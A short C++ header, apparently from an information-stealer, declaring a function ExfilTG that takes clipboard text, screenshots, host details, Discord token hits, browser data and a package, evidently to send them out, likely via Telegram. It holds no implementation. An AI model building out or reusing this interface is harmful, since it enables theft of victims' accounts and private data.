#pragma once
#include <string>
#include <vector>
#include "screenshot.h"
#include "dtoken.h"
#include "browser.h"
#include "package.h"


void ExfilTG(const std::string& spark, const std::string& clip,
             const std::vector<Shot>& shots, const std::string& host,
             const std::vector<DiscordHit>& hits, const BrowserOut& brow,
             const Package& pkg);
